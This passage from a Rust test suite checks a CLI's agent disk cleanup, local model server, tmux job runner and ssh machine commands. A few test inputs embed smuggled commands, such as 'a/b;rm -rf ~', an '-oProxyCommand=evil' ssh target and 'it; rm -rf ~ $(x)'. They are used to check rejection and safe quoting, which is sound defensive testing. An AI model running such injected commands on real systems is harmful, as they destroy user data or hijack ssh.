    t.stub("nvidia-smi", "#!/bin/sh\necho 16303\n");
    let r = t.run(&["agent", "disk"]);
    assert_eq!(r.out.lines().next().unwrap(), "0 B free; suspend needs 17 GB in /var/lib/systemd/sleep");
}

#[test]
fn agent_disk_delete_only_what_it_lists_one_entry_at_a_time_never_a_root_a_symlink_or_anything_else() {
    let mut t = T::new().user();
    disk_env(&mut t);
    let tmp = t.s("vartmp");
    let r = t.run(&["agent", "disk", "--delete", &format!("{tmp}/vm")]);
    assert_eq!(r.status, 0, "{}", r.all());
    assert!(!t.p("vartmp/vm").exists());
    assert_eq!(r.out, format!("deleted {tmp}/vm (5.0 KB)\n"));
    t.run(&["agent", "disk", "--delete", &t.s("home/.cache/browsers")]);
    assert!(!t.p("home/.cache/browsers").exists());
    t.run(&["agent", "disk", "--delete", &t.s("vartmp/pulsar-agents/s1")]);
    assert!(!t.p("vartmp/pulsar-agents/s1").exists());
    let cache = t.s("home/.cache");
    // a session's folder, not what is in it
    fs::create_dir_all(t.p("vartmp/pulsar-agents/s2/inner")).unwrap();
    for p in [
        t.s("vartmp/pulsar-agents/s2/inner"),
        tmp.clone(),
        cache.clone(),
        t.s("vartmp/pulsar-agents"),
        format!("{cache}/tiny/x"),
        format!("{tmp}/link"),
        t.s("elsewhere"),
        t.s("home"),
        "vartmp/x".into(),
        format!("{cache}/../.cache/tiny"),
        format!("{cache}//tiny"),
        format!("{tmp}/missing"),
    ] {
        let r = t.run(&["agent", "disk", "--delete", &p]);
        assert_eq!(r.status, 1, "deleted {p}");
        assert_eq!(r.err, format!("pulsar: not one of the things agent disk lists: {p}\n"));
    }
    assert!(t.p("elsewhere").exists() && t.p("home/.cache/tiny/x").exists() && t.p("vartmp/pulsar-agents/s2").exists());
    let r = t.run(&["agent", "disk", "--delete"]);
    assert_eq!(r.err, "pulsar: usage: pulsar agent disk [--json] | --delete <path>\n");
}

#[test]
fn agent_disk_and_agent_model_refuse_root() {
    if !root() {
        return;
    }
    let t = T::new();
    for (c, w) in [("disk", "agent disk"), ("model", "agent model")] {
        let r = t.run(&["agent", c]);
        assert_eq!((r.status, r.err.clone()), (1, format!("pulsar: '{w}' configures your session, so run it without sudo\n")));
    }
}

// ---------------------------------------------------------------------------
// model.sh: agent model
// ---------------------------------------------------------------------------

fn model_env(t: &mut T) {
    let (q, m, log) = (t.s("quadlets"), t.s("models"), t.s("systemctl.log"));
    t.set("PULSAR_QUADLET_DIR", &q);
    t.set("PULSAR_MODEL_DIR", &m);
    t.set("SYSTEMCTL_LOG", &log);
    t.stub("systemctl", "#!/bin/sh\necho \"$*\" >> \"$SYSTEMCTL_LOG\"\ncase \"$*\" in *is-active*) echo active ;; esac\n");
    t.stub("podman", "#!/bin/sh\nexit 0\n");
}

fn unit(t: &T) -> String {
    t.read("quadlets/pulsar-model.container")
}

#[test]
fn agent_model_on_cuda_on_the_nvidia_image_a_key_127_0_0_1_only_and_no_autostart() {
    let mut t = T::new().user();
    model_env(&mut t);
    fs::write(t.p("manifest.json"), MANIFEST.replace("vanilla", "nvidia")).unwrap();
    let r = t.run(&["agent", "model", "on", "--model", "owner/Some-GGUF:Q4_K_M"]);
    assert_eq!(r.status, 0, "{}", r.all());
    let u = unit(&t);
    for l in ["Image=ghcr.io/ggml-org/llama.cpp:server-cuda", "AddDevice=nvidia.com/gpu=all", "PublishPort=127.0.0.1:8080:8080"] {
        assert!(u.lines().any(|x| x == l), "{l}\n{u}");
    }
    assert!(u.contains("-hf owner/Some-GGUF:Q4_K_M --jinja"));
    assert!(u.contains("--api-key-file /run/model-key --cors-origins http://127.0.0.1:8080"));
    assert!(!u.contains("[Install]"));
    let key = t.p("home/.config/pulsar/model-key");
    assert_eq!(fs::metadata(&key).unwrap().permissions().mode() & 0o777, 0o600);
    let k = fs::read_to_string(&key).unwrap();
    assert!(k.len() == 64 && k.bytes().all(|b| b.is_ascii_hexdigit()));
    assert!(t.read("systemctl.log").lines().any(|l| l == "--user restart pulsar-model.service"));
    assert!(t.read("systemctl.log").starts_with("--user daemon-reload\n"));
    let home = t.s("home");
    assert_eq!(
        r.out,
        format!(
            "starting owner/Some-GGUF:Q4_K_M (cuda); the first start downloads the image and the model\nendpoint http://127.0.0.1:8080/v1  (OpenAI-compatible)\nkey      {home}/.config/pulsar/model-key  (every request needs it)\naider    aider --openai-api-base http://127.0.0.1:8080/v1 --openai-api-key \"$(cat {home}/.config/pulsar/model-key)\" --model openai/Some-GGUF\nto start it at each login: pulsar agent model on --at-login\n"
        )
    );
    // the key stays as it was
    t.run(&["agent", "model", "on", "--model", "owner/Some-GGUF", "--at-login"]);
    assert!(unit(&t).lines().any(|l| l == "WantedBy=default.target"));
    assert_eq!(fs::read_to_string(&key).unwrap(), k);
    // status reads the unit back
    let r = t.run(&["agent", "model"]);
    assert!(r.out.starts_with("model    active  owner/Some-GGUF\n"), "{}", r.out);
}

#[test]
fn agent_model_on_vulkan_where_there_is_a_gpu_but_no_nvidia_image_cpu_where_there_is_none() {
    let mut t = T::new().user();
    model_env(&mut t);
    fs::create_dir_all(t.p("dri")).unwrap();
    t.set("PULSAR_DRI", &t.s("dri"));
    assert_eq!(t.run(&["agent", "model", "on"]).status, 0);
    let u = unit(&t);
    assert!(u.lines().any(|l| l == "Image=ghcr.io/ggml-org/llama.cpp:server-vulkan"));
    assert!(u.lines().any(|l| l == "AddDevice=/dev/dri"));
    assert!(u.contains("-hf bartowski/Qwen2.5-Coder-7B-Instruct-GGUF --jinja"));
    t.set("PULSAR_DRI", &t.s("none"));
    t.run(&["agent", "model", "on"]);
    let u = unit(&t);
    assert!(u.lines().any(|l| l == "Image=ghcr.io/ggml-org/llama.cpp:server"));
    assert!(!u.contains("AddDevice"));
    // the device line is left empty, as the heredoc leaves it
    assert!(u.contains("Image=ghcr.io/ggml-org/llama.cpp:server\n\nPublishPort="));
}

#[test]
fn agent_model_adds_opencodes_provider_beside_its_others_with_the_key_and_off_takes_it_back() {
    let mut t = T::new().user();
    model_env(&mut t);
    fs::create_dir_all(t.p("home/.config/opencode")).unwrap();
    fs::write(t.p("home/.config/opencode/opencode.json"), "{\"model\":\"anthropic/claude\",\"provider\":{\"mine\":{\"name\":\"Mine\"}}}\n").unwrap();
    let r = t.run(&["agent", "model", "on", "--model", "owner/Coder-GGUF"]);
    assert!(r.out.contains("opencode: added the \"Local (Pulsar)\" provider (pick it with /models)\n"), "{}", r.all());
    let f = t.p("home/.config/opencode/opencode.json");
    let key = t.read("home/.config/pulsar/model-key");
    let j = fs::read_to_string(&f).unwrap();
    assert!(j.contains("\"model\": \"anthropic/claude\"") && j.contains("\"name\": \"Mine\""), "{j}");
    assert!(j.contains(&format!("\"baseURL\": \"http://127.0.0.1:8080/v1\",\n        \"apiKey\": \"{key}\"")), "{j}");
    assert!(j.contains("\"Coder-GGUF\": {\n          \"name\": \"Coder-GGUF\",\n          \"tool_call\": true"), "{j}");
    // it holds the key: the user's alone
    assert_eq!(fs::metadata(&f).unwrap().permissions().mode() & 0o777, 0o600);
    fs::create_dir_all(t.p("models")).unwrap();
    let r = t.run(&["agent", "model", "off"]);
    assert!(!t.p("quadlets/pulsar-model.container").exists());
    let j = fs::read_to_string(&f).unwrap();
    assert!(!j.contains("pulsar-local") && j.contains("\"name\": \"Mine\""), "{j}");
    assert!(r.out.starts_with("stopped and removed the local model server\n"), "{}", r.out);
    assert!(r.out.contains("--purge deletes them"), "{}", r.out);
    let r = t.run(&["agent", "model", "off", "--purge"]);
    assert!(!t.p("models").exists());
    assert_eq!(
        r.out,
        format!("the local model server is not set up\ndeleted the downloaded models in {}\n", t.s("models"))
    );
}

#[test]
fn agent_model_refuses_what_is_not_a_hugging_face_repo() {
    let mut t = T::new().user();
    model_env(&mut t);
    let r = t.run(&["agent", "model", "on", "--model", "justaname"]);
    assert_eq!(r.err, "pulsar: --model wants a Hugging Face repo, owner/name[:quant] (got: justaname)\n");
    let r = t.run(&["agent", "model", "on", "--model", "a/b;rm -rf ~"]);
    assert_eq!(r.status, 1);
    assert_eq!(r.err, "pulsar: not a model reference: a/b;rm -rf ~\n");
    assert!(!t.p("quadlets/pulsar-model.container").exists());
    let r = t.run(&["agent", "model", "on", "--model"]);
    assert_eq!(r.err, "pulsar: --model wants a Hugging Face repo[:quant]\n");
    let r = t.run(&["agent", "model", "frob", "--x"]);
    assert_eq!(r.err, "pulsar: unknown option: --x (see: pulsar agent --help)\n");
    let r = t.run(&["--json", "agent", "model"]);
    assert_eq!(r.err, "pulsar: 'agent model' has no --json output\n");
}

// ---------------------------------------------------------------------------
// job.sh: pulsar job
// ---------------------------------------------------------------------------

fn job_env(t: &mut T) {
    let (sock, jobs) = ("jobs-test".to_string(), t.s("jobs"));
    t.set("PULSAR_JOB_TMUX_SOCKET", &sock);
    t.set("PULSAR_JOBS", &jobs);
}

#[test]
fn job_runs_on_a_tmux_of_its_own_logs_says_how_it_ended_on_the_desktop_and_to_the_session_that_asked() {
    let mut t = T::new();
    job_env(&mut t);
    let home = t.s("home");
    let r = t.run(&["job", "run", "--name", "t1", "--dir", &home, "--notify", "a", "--", "bash", "-c", "echo one; echo two; exit 3"]);
    assert_eq!(r.status, 0, "{}", r.all());
    assert_eq!(r.out, "t1 is running in ~: pulsar job log t1, pulsar job attach t1\n");
    t.wait_done("t1");
    let r = t.run(&["job", "list", "--json"]);
    assert!(r.out.contains("\"name\":\"t1\",\"state\":\"done\""), "{}", r.out);
    assert!(r.out.contains("\"status\":3,\"notify\":\"a\""), "{}", r.out);
    assert_eq!(t.run(&["job", "log", "t1"]).out, "one\ntwo\n");
    assert!(t.read("notes").contains("--app-name=Pulsar --icon=digital.arclight.Pulsar.Agents -- Job t1 failed (exit 3) two"), "{}", t.read("notes"));
    // the session that asked: told through agent send, the front's own now
    // (nothing handed to bash; it asks the agents' server whether a runs,
    // unless it runs as root, which agent send refuses);
    // tests/messages.rs follows the notice into the log
    let front = fs::canonicalize(BIN).unwrap();
    let token = t.read("jobs/t1.job").lines().find_map(|l| l.strip_prefix("token=").map(String::from)).unwrap();
    assert_eq!(t.sh_log(), "");
    let calls = t.read("tmux/calls");
    assert!(root() || (calls.contains("[\"-L\", \"pulsar-agents\", ") && calls.contains("\"has-session\", \"-t\", \"=a\"]")), "{calls}");
    assert_eq!(token.len(), 32);
    // the pane ran with this binary as its CLI and the token
    let calls = t.read("tmux/calls");
    assert!(calls.contains(&format!("\"PULSAR_JOB_CLI={}\"", front.display())) && calls.contains(&format!("\"PULSAR_JOB_TOKEN={token}\"")));
    // a running one stops, keeps its log, then goes
    t.run(&["job", "run", "--name", "t2", "--dir", &home, "--", "bash", "-c", "echo started; sleep 60"]);
    std::thread::sleep(Duration::from_millis(500));
    let r = t.run(&["job", "rm", "t2"]);
    assert_eq!((r.status, r.err.as_str()), (1, "pulsar: t2 is running; pulsar job stop t2 first\n"));
    assert_eq!(t.run(&["job", "stop", "t2"]).out, "stopped t2\n");
    let r = t.run(&["job", "list", "--json"]);
    assert!(r.out.contains("\"name\":\"t2\",\"state\":\"stopped\""), "{}", r.out);
    assert_eq!(t.run(&["job", "log", "t2"]).out, "started\n");
    // anyone but its pane saying how it ended is refused (and stopped stays stopped)
    let r = t.run(&["job", "done", "t2", "143"]);
    assert_eq!((r.status, r.err.as_str()), (1, "pulsar: only t2's own pane says how it ended\n"));
    assert!(t.run(&["job", "list", "--json"]).out.contains("\"name\":\"t2\",\"state\":\"stopped\""));
    assert_eq!(t.run(&["job", "rm", "t2"]).out, "removed t2\n");
    assert!(!t.p("jobs/t2.job").exists() && !t.p("jobs/t2.log").exists());
    assert_ne!(t.run(&["job", "run", "--name", "bad name", "--", "true"]).status, 0);
    assert_ne!(t.run(&["job", "run", "--notify", "a;b", "--", "true"]).status, 0);
    // the list as text, through column
    let r = t.run(&["job", "list"]);
    assert_eq!(r.out, "t1  done (exit 3)  bash -c 'echo one; echo two; exit 3'\n");
    assert_eq!(t.run(&["job", "wait", "t1"]).status, 3);
    assert_eq!(t.run(&["job", "attach", "t1"]).out, "attached t1\n");
}

#[test]
fn job_words_ending_in_semicolon_run_whole_only_its_pane_says_how_it_ended_names_are_names_an_ended_ones_name_is_free_no_agents_environment() {
    let mut t = T::new();
    job_env(&mut t);
    let home = t.s("home");
    let r = t.run(&[
        "job", "run", "--name", "semi", "--dir", &home, "--", "sh", "-c",
        "printf \"%s|\" \"$@\"; echo; env | grep -c \"^PULSAR_SESSION_RECORD=\" || true", "x", "a;", ";", "b",
    ]);
    assert_eq!(r.status, 0, "{}", r.all());
    t.wait_done("semi");
    assert_eq!(t.run(&["job", "log", "semi"]).out, "a;|;|b|\n0\n");
    // a forged end: refused, and the real one stands
    assert_ne!(t.run(&["job", "done", "semi", "7"]).status, 0);
    assert_ne!(t.run(&["job", "done", "semi", "7", "nottheone"]).status, 0);
    assert!(t.run(&["job", "list", "--json"]).out.contains("\"status\":0"));
    // names are names in every command
    fs::write(t.p("x.job"), "keep\n").unwrap();
    for c in ["log", "wait", "stop", "rm", "attach"] {
        let r = t.run(&["job", c, "../x"]);
        assert_eq!((r.status, r.err.as_str()), (1, "pulsar: no job called '../x' (pulsar job list)\n"), "{c}");
    }
    assert!(t.p("x.job").exists());
    // an ended job's name runs again; a job started from an agent session has none of its environment
    t.set("PULSAR_SESSION_RECORD", "/x/y.session");
    let r = t.run(&["job", "run", "--name", "semi", "--dir", &home, "--", "sh", "-c", "env | grep -c \"^PULSAR_SESSION_RECORD=\" || true"]);
    assert_eq!(r.status, 0, "{}", r.all());
    t.wait_done("semi");
    assert_eq!(t.run(&["job", "log", "semi"]).out, "0\n");
    // what it ran, its words quoted for a shell (shlex)
    let rec = t.read("jobs/semi.job");
    assert!(rec.contains("command=sh -c 'env | grep -c \"''^PULSAR_SESSION_RECORD=\" || true'\n"), "{rec}");
    // a control character in a word is written out (a line break would
    // end the record's line), a multibyte letter is as it is
    let r = t.run(&["job", "run", "--name", "q", "--dir", &home, "--", "true", "a\tb", "~x", "x=~y", "#a", "a#", "é", "\u{1}", "a,b", ""]);
    assert_eq!(r.status, 0, "{}", r.all());
    t.wait_done("q");
    assert!(t.read("jobs/q.job").contains("command=true 'a\\tb' '~x' 'x=~y' '#a' 'a#' 'é' '\\x01' 'a,b' ''\n"), "{}", t.read("jobs/q.job"));
}

#[test]
fn a_job_ends_through_the_cli_at_its_path_though_the_file_was_replaced_while_it_ran() {
    // an update or a rebuild puts a new file at the path; the pane's `job
    // done` runs that one, not "<path> (deleted)"
    let mut t = T::new();
    job_env(&mut t);
    use std::os::fd::AsRawFd;
    let cli = t.p("pulsar");
    fs::copy(BIN, &cli).unwrap();
    // the running program is the old file, gone from its path
    let old = fs::File::open(&cli).unwrap();
    fs::copy(BIN, t.p("pulsar.new")).unwrap();
    fs::rename(t.p("pulsar.new"), &cli).unwrap();
    let home = t.s("home");
    let r = t
        .cmd(format!("/proc/self/fd/{}", old.as_raw_fd()), &["job", "run", "--name", "r1", "--dir", &home, "--", "true"])
        .output()
        .unwrap();
    assert!(r.status.success(), "{}", String::from_utf8_lossy(&r.stderr));
    t.wait_done("r1");
    assert!(t.read("tmux/calls").contains(&format!("\"PULSAR_JOB_CLI={}\"", cli.display())), "{}", t.read("tmux/calls"));
}

#[test]
fn a_jobs_notice_comes_only_from_that_jobs_own_pane() {
    // the job's half of the bats case; agent send and agent stage are bash's
    let mut t = T::new();
    job_env(&mut t);
    let home = t.s("home");
    t.run(&["job", "run", "--name", "t1", "--dir", &home, "--", "true"]);
    t.wait_done("t1");
    // it asked to tell nobody: nothing was handed to agent send
    assert_eq!(t.sh_log(), "");
    let rec = t.read("jobs/t1.job");
    assert_eq!(fs::metadata(t.p("jobs/t1.job")).unwrap().permissions().mode() & 0o777, 0o600);
    assert!(rec.starts_with(&format!("dir={home}\ncommand=true\nstarted=")), "{rec}");
    assert!(rec.contains("\nnotify=\ntoken=") && rec.contains("\nstatus=0\nended="), "{rec}");
    // a job named from its command, and the time
    let r = t.run(&["job", "run", "--dir", &home, "--", "/bin/my.prog", "x"]);
    assert!(r.out.starts_with("my-prog-") && r.out.contains(" is running in ~: "), "{}", r.out);
    let r = t.run(&["job", "run", "--dir", &t.s("nowhere"), "--", "true"]);
    assert_eq!(r.err, format!("pulsar: no folder {}\n", t.s("nowhere")));
    let r = t.run(&["job", "log", "t1", "--lines", "x"]);
    assert_eq!(r.err, "pulsar: --lines wants a number\n");
    let r = t.run(&["job", "list", "extra"]);
    assert!(r.err.starts_with("pulsar: usage: pulsar job run [--name <name>]"));
    let r = t.run(&["job", "list", "--json"]);
    assert_eq!(r.status, 0, "{}", r.err);
    // tmux is needed to run one
    fs::remove_file(t.p("stub/tmux")).unwrap();
    assert_eq!(t.run(&["job", "run", "--", "true"]).err, "pulsar: required tool not found: tmux\n");
    assert!(t.run(&["job", "--help"]).out.starts_with("usage: pulsar job run"));
}

#[test]
fn the_fronts_own_stdout_on_a_closed_pipe_ends_it_by_sigpipe_as_it_ends_bash() {
    // a child's input nobody reads only ends the writing (run::writer);
    // the front's own output to a pipe nobody reads ends the front, by
    // SIGPIPE, as it ends bash: not a "write error" and exit 1
    use std::os::fd::FromRawFd;
    use std::os::unix::process::ExitStatusExt;
    let t = T::new();
    for line in [vec!["help", "verify"], vec!["--version"]] {
        let mut fds = [0; 2];
        assert_eq!(unsafe { libc::pipe(fds.as_mut_ptr()) }, 0);
        unsafe { libc::close(fds[0]) };
        let w = unsafe { std::os::fd::OwnedFd::from_raw_fd(fds[1]) };
        let o = t.cmd(BIN, &line).stdin(Stdio::null()).stdout(Stdio::from(w)).stderr(Stdio::piped()).output().unwrap();
        assert_eq!(o.status.signal(), Some(libc::SIGPIPE), "{line:?}: {:?} {}", o.status, String::from_utf8_lossy(&o.stderr));
        assert!(o.stderr.is_empty(), "{line:?}");
    }
}

// ---------------------------------------------------------------------------
// machine.sh: pulsar machine
// ---------------------------------------------------------------------------

const MACHINE_USAGE: &str = "usage: pulsar machine add <name> <ssh target> | remove <name> | list | check [<name>] | sessions [--hold <name>]...
       pulsar machine run <name> <agent> [--name <session>] [--dir <folder>] [--prompt <text> [--stage]] [--sandbox]
       pulsar machine job <name> [--name <job>] [--dir <folder>] [--notify <session>] -- <command>...
       pulsar machine fetch <name> <session> [--dir <folder>]
       pulsar machine exec <name> -- agent <args> | job wait|log|list|stop <args>
       pulsar machine shell <name> [--dir <folder>]
       pulsar machine discover | announce [on|off]
       pulsar machine pair [--start | --status <id> | --cancel <id> | --list | --revoke <phone>]
       pulsar machine --no-connect ...: only over a connection that is already open";

impl T {
    fn unset(&mut self, k: &str) {
        self.env.retain(|(a, _)| a != k);
    }

    fn lines(&self, rel: &str) -> Vec<String> {
        self.read(rel).lines().map(String::from).collect()
    }

    fn connects(&self) -> usize {
        self.lines("ssh.log.connects").len()
    }

    /// the binary run in a folder
    fn run_in(&self, dir: &Path, args: &[&str]) -> R {
        let o = self.cmd(BIN, args).current_dir(dir).env("PWD", dir).stdin(Stdio::null()).output().unwrap();
        R {
            status: o.status.code().unwrap_or(-1),
            out: String::from_utf8_lossy(&o.stdout).into_owned(),
            err: String::from_utf8_lossy(&o.stderr).into_owned(),
        }
    }
}

/// machines: ssh a stand-in that runs the far side here, each target with a
/// home of its own under remotes/; the far side's pulsar a stand-in too
/// (machine receive there is this binary's).
fn machine_env(t: &mut T) {
    for d in ["remotes", "run", "tmp"] {
        fs::create_dir_all(t.p(d)).unwrap();
    }
    t.stub("ssh", SSH);
    t.stub("far", FAR);
    let v: Vec<(&str, String)> = vec![
        ("REMOTES", t.s("remotes")),
        ("SSH_LOG", t.s("ssh.log")),
        ("FAR_LOG", t.s("far.log")),
        ("XDG_RUNTIME_DIR", t.s("run")),
        ("PULSAR_SSH", t.s("stub/ssh")),
        ("PULSAR_REMOTE_CLI", t.s("stub/far")),
        ("FRONT", BIN.to_string()),
        ("TMPDIR", t.s("tmp")),
    ];
    for (k, x) in v {
        t.set(k, &x);
    }
}

fn machines_file(t: &T) -> PathBuf {
    t.p("home/.config/pulsar/machines")
}

fn add_line(t: &T, line: &str) {
    let f = machines_file(t);
    fs::create_dir_all(f.parent().unwrap()).unwrap();
    let mut s = fs::read_to_string(&f).unwrap_or_default();
    s.push_str(line);
    fs::write(&f, s).unwrap();
}

/// The far side's runs, one JSON list of words a line.
fn far_runs(t: &T) -> Vec<String> {
    t.lines("far.log")
}

#[test]
fn machine_add_list_remove_a_name_and_an_ssh_target_checked_for_pulsar_over_ssh_first() {
    let mut t = T::new();
    machine_env(&mut t);
    let r = t.run(&["machine", "add", "magnetar", "nick@magnetar"]);
    assert_eq!((r.status, r.out.as_str(), r.err.as_str()), (0, "added magnetar (nick@magnetar): pulsar 26.9.1\n", ""));
    assert!(
        t.lines("ssh.log").iter().any(|l| l.starts_with("nick@magnetar|tty=0|") && l.ends_with("/stub/far --version")),
        "{}",
        t.read("ssh.log")
    );
    t.run(&["machine", "add", "box", "other"]);
    t.run(&["machine", "add", "magnetar", "nick@10.0.0.5"]);
    let r = t.run(&["machine", "list", "--json"]);
    assert_eq!(r.out, "[{\"name\":\"box\",\"target\":\"other\"},{\"name\":\"magnetar\",\"target\":\"nick@10.0.0.5\"}]\n");
    assert_eq!(fs::read_to_string(machines_file(&t)).unwrap(), "box\tother\nmagnetar\tnick@10.0.0.5\n");
    assert!(!t.p("home/.config/pulsar/machines.tmp").exists());
    assert_eq!(t.run(&["machine", "list"]).out, "box       other\nmagnetar  nick@10.0.0.5\n");
    let r = t.run(&["machine", "add", "gone", "down"]);
    assert_eq!(r.status, 1);
    assert_eq!(
        r.err,
        "pulsar: could not reach Pulsar on down over ssh (BatchMode: no prompts; ssh down once to accept its key): ssh: connect to host down port 22: No route to host\n"
    );
    for (bad, why) in [
        ("local", "'local' can't be a machine's name"),
        ("", "'' can't be a machine's name"),
        ("Big", "a machine's name is lowercase letters, digits and -: 'Big'"),
        ("-x", "a machine's name is lowercase letters, digits and -: '-x'"),
        ("a b", "a machine's name is lowercase letters, digits and -: 'a b'"),
    ] {
        let r = t.run(&["machine", "add", bad, "x"]);
        assert_eq!((r.status, r.err.clone()), (1, format!("pulsar: {why}\n")), "took the name '{bad}'");
    }
    for bad in ["-oProxyCommand=evil", "a b", "a\tb", ""] {
        let r = t.run(&["machine", "add", "ok", bad]);
        assert_eq!((r.status, r.err.clone()), (1, format!("pulsar: not an ssh target: '{bad}'\n")), "took the target '{bad}'");
    }
    assert_eq!(t.run(&["machine", "add", "x"]).err, format!("pulsar: {MACHINE_USAGE}\n"));
    assert_eq!(t.run(&["machine", "remove", "box"]).out, "removed box\n");
    assert_eq!(t.run(&["machine", "list", "--json"]).out, "[{\"name\":\"magnetar\",\"target\":\"nick@10.0.0.5\"}]\n");
    let r = t.run(&["machine", "remove", "nope"]);
    assert_eq!((r.status, r.err.as_str()), (1, "pulsar: no machine called nope (pulsar machine list)\n"));
    t.run(&["machine", "remove", "magnetar"]);
    // bare `machine` is list
    assert_eq!(t.run(&["machine"]).out, "no machines  (pulsar machine add <name> <ssh target>)\n");
    fs::remove_file(machines_file(&t)).unwrap();
    assert_eq!(t.run(&["machine", "list", "--json"]).out, "[]\n");
}

#[test]
fn machine_sessions_every_machines_sessions_each_marked_with_its_machine_one_thats_down_is_said_not_fatal() {
    let mut t = T::new();
    machine_env(&mut t);
    t.run(&["machine", "add", "a", "ta"]);
    t.run(&["machine", "add", "b", "tb"]);
    add_line(&t, "down\tdown\n");
    fs::write(t.p("remotes/ta/sessions/train.session"), "agent=claude\ndir=/home/x/my proj\n").unwrap();
    fs::write(t.p("remotes/tb/sessions/fix.session"), "agent=codex\ndir=/srv/y\n").unwrap();
    let r = t.run(&["machine", "sessions", "--json"]);
    assert_eq!(r.status, 0, "{}", r.all());
    assert_eq!(
        r.out,
        concat!(
            r#"{"machines":[{"name":"a","ok":true},{"name":"b","ok":true},{"name":"down","ok":false,"why":"unreachable","error":"ssh: connect to host down port 22: No route to host"}],"#,
            r#""sessions":[{"name":"train","agent":"claude","dir":"/home/x/my proj","state":"ended","machine":"a"},{"name":"fix","agent":"codex","dir":"/srv/y","state":"ended","machine":"b"}]}"#,
            "\n"
        )
    );
    // every machine asked, from no terminal
    assert!(t.lines("ssh.log").iter().filter(|l| l.contains(" agent sessions --json")).all(|l| l.contains("|tty=0|")));
    let r = t.run(&["machine", "sessions"]);
    assert_eq!(
        r.out,
        "down: unreachable (ssh: connect to host down port 22: No route to host)\na\ttrain\tclaude\tended\t/home/x/my proj\nb\tfix\tcodex\tended\t/srv/y\n"
    );
    // its scratch folder is gone
    assert_eq!(fs::read_dir(t.p("tmp")).unwrap().count(), 0);
    // no machines: nothing to say, still JSON
    fs::remove_file(machines_file(&t)).unwrap();
    assert_eq!(t.run(&["machine", "sessions", "--json"]).out, "{\"machines\": [], \"sessions\": []}\n");
}

#[test]
fn machine_sessions_one_machines_bad_answer_drops_only_its_own_rows() {
    let mut t = T::new();
    machine_env(&mut t);
    t.run(&["machine", "add", "good", "good"]);
    t.run(&["machine", "add", "bad", "bad"]);
    fs::write(t.p("remotes/good/sessions/fine.session"), "agent=claude\n").unwrap();
    fs::write(t.p("remotes/bad/answer"), "[1, \"x\", {\"name\": \"ok-there\"}, {\"title\": \"no name\"}]\n").unwrap();
    let r = t.run(&["--json", "machine", "sessions"]);
    assert_eq!(r.status, 0, "{}", r.all());
    assert!(
        r.out.contains(r#""sessions":[{"name":"fine","agent":"claude","dir":null,"state":"ended","machine":"good"},{"name":"ok-there","machine":"bad"}]"#),
        "{}",
        r.out
    );
    // an answer that isn't a list at all: that machine is down, the rest stand
    fs::write(t.p("remotes/bad/answer"), "{\"name\": \"x\"}\n").unwrap();
    let r = t.run(&["--json", "machine", "sessions"]);
    assert!(r.out.starts_with(r#"{"machines":[{"name":"good","ok":true},{"name":"bad","ok":false,"why":"unreachable","error":""}]"#), "{}", r.out);
}

#[test]
fn machine_exec_only_pulsar_agent_on_the_far_side_words_passed_through_as_written_the_apps_view_and_json_along() {
    let mut t = T::new();
    machine_env(&mut t);
    t.run(&["machine", "add", "a", "ta"]);
    let r = t.run(&["machine", "exec", "a", "--", "agent", "sessions", "--title", "w", "it; rm -rf ~ $(x) \"q\""]);
    assert_eq!(r.status, 0, "{}", r.all());
    assert_eq!(far_runs(&t).last().unwrap(), r#"["agent", "sessions", "--title", "w", "it; rm -rf ~ $(x) \"q\""]"#);
    // a line break and an é reach it as written
    t.run(&["machine", "exec", "a", "--", "agent", "inbox", "two\nlines é"]);
    assert_eq!(far_runs(&t).last().unwrap(), r#"["agent", "inbox", "two\nlines \u00e9"]"#);
    t.run(&["machine", "exec", "a", "--", "agent", "sessions", "--json"]);
    assert_eq!(far_runs(&t).last().unwrap(), r#"["agent", "sessions", "--json"]"#);
    // --json before the --, where this CLI reads it, goes along too
    t.run(&["--json", "machine", "exec", "a", "--", "agent", "sessions"]);
    assert_eq!(far_runs(&t).last().unwrap(), r#"["agent", "--json", "sessions"]"#);
    t.set("PULSAR_AGENT_VIEW", "1");
    t.run(&["machine", "exec", "a", "--", "agent", "sessions", "--json"]);
    assert!(
        t.read("ssh.log").lines().last().unwrap().contains("|env 'PULSAR_AGENT_VIEW=1' 'PULSAR_AGENT_VIEW_MOUSE=on' "),
        "{}",
        t.read("ssh.log")
    );
    // the view's tag goes along; one that isn't a plain word doesn't
    t.set("PULSAR_AGENT_VIEW_TAG", "a1b2v3");
    t.run(&["machine", "exec", "a", "--", "agent", "sessions", "--json"]);
    assert!(t.read("ssh.log").lines().last().unwrap().contains("'PULSAR_AGENT_VIEW_MOUSE=on' 'PULSAR_AGENT_VIEW_TAG=a1b2v3' "));
    t.set("PULSAR_AGENT_VIEW_TAG", "x;id");
    t.run(&["machine", "exec", "a", "--", "agent", "sessions", "--json"]);
    assert!(!t.read("ssh.log").lines().last().unwrap().contains("VIEW_TAG"));
    // an app that sends the wheel keys (to a machine whose sessions say
    // view_wheel) asks for the mouse off there, so a drag selects
    t.set("PULSAR_AGENT_VIEW_WHEEL", "keys");
    t.run(&["machine", "exec", "a", "--", "agent", "attach", "s"]);
    assert!(t.read("ssh.log").lines().last().unwrap().contains("|env 'PULSAR_AGENT_VIEW=1' 'PULSAR_AGENT_VIEW_MOUSE=off' "), "{}", t.read("ssh.log"));
    t.set("PULSAR_AGENT_VIEW_WHEEL", "other");
    t.run(&["machine", "exec", "a", "--", "agent", "attach", "s"]);
    assert!(t.read("ssh.log").lines().last().unwrap().contains("|env 'PULSAR_AGENT_VIEW=1' 'PULSAR_AGENT_VIEW_MOUSE=on' "), "{}", t.read("ssh.log"));
    t.unset("PULSAR_AGENT_VIEW_WHEEL");
    t.unset("PULSAR_AGENT_VIEW");
    t.unset("PULSAR_AGENT_VIEW_TAG");
    let not_app = "pulsar: machine exec runs the agent and job commands the Agents app uses there (agent: sessions, attach, diff, undo, inbox, stage, sizes, read, usage; job: wait, log, list, stop). For anything else: pulsar machine shell a\n";
    let usage = format!("pulsar: {MACHINE_USAGE}\n");
    for (bad, err) in [
        (vec!["--", "sh", "-c", "id"], usage.as_str()),
        (vec!["--", "doctor"], usage.as_str()),
        (vec!["agent", "sessions"], usage.as_str()),
        (vec!["--"], usage.as_str()),
        (vec!["--", "agent", "sandbox", "off"], not_app),
        (vec!["--", "agent", "run", "claude", "--no-sandbox"], not_app),
        (vec!["--", "agent", "disk", "--delete", "/x"], not_app),
        (vec!["--", "agent"], not_app),
        (vec!["--", "job", "run", "--", "true"], usage.as_str()),
    ] {
        let mut a = vec!["machine", "exec", "a"];
        a.extend(bad.iter());
        let r = t.run(&a);
        assert_eq!((r.status, r.err.as_str()), (1, err), "ran: {bad:?}");
    }
